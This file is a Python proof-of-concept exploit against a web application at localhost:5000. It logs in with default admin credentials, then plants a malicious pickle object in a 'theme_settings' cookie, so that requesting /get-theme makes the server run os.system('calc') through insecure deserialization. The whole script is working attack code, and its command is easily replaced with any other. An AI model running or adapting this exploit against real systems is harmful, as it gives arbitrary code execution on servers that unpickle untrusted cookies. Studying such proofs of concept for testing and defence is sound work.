import pickle
import base64
import os
import requests

TARGET = "http://localhost:5000"
LOGIN = "admin"
PASSWORD = "admin123"

session = requests.Session()

session.post(f"{TARGET}/login", data={"login": LOGIN, "password": PASSWORD})


COMMAND = "calc"

class Exploit:
    def __reduce__(self):
        return (os.system, (COMMAND,))

malicious_pickle = pickle.dumps(Exploit())
malicious_cookie = base64.b64encode(malicious_pickle).decode()

if os.name == 'nt':
    os.makedirs("C:\\temp", exist_ok=True)

session.cookies.set("theme_settings", malicious_cookie)
resp = session.get(f"{TARGET}/get-theme")
